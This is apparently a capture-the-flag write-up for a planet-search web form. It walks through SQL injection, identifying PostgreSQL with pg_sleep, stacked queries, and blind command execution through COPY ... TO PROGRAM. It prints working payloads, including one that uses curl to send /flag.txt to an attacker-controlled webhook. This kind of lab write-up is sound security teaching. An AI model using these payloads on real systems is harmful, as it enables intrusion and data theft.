Upon visiting the website, the user is greeted with a form to search for a planet by name. When querying for things like 'Mars', 'Venus', etc. the website will respond with "Signal found" if the planet exists in the database, and "Signal not found" if it does not.

<br>

Based on the behavior, it's safe to assume that what's going on in the backend is SQL queries to the database.

Upon testing a simple payload like `'OR 1=1;-- `, I get a "Signal found" response, indicating that the query was successful, meaning it's vulnerable to SQL injection.

<br>

When performing SQL injection, my favorite method to fingerprint what DBMS is running is running a `sleep` command from the different DBMSes. After attempting multiple, I get a successful sleep using `'; SELECT pg_sleep(5);-- `. This tells me that I'm able to use stacked queries and that the DBMS is PostgreSQL.

I had already known from previous research that you can get RCE using the `COPY ... TO PROGRAM` command in PostgreSQL. Since the RCE is blind (the page only ever reports "signal found" / "no signal"), I need an out-of-band (OOB) channel to get the command output back. The easiest one is `curl`: I stand up a webhook I control (e.g. a `webhook.site` URL or `nc`/an HTTP listener), then have the injected command POST the flag to it.

<br>

The flag lives at `/flag.txt` inside the DB container, so I exfil it with:
```sql
'; COPY (SELECT '') TO PROGRAM 'curl -s https://<your-webhook> --data-binary @/flag.txt';--
```

<br>

Checking my webhook, I receive the contents of `/flag.txt` and get the flag.
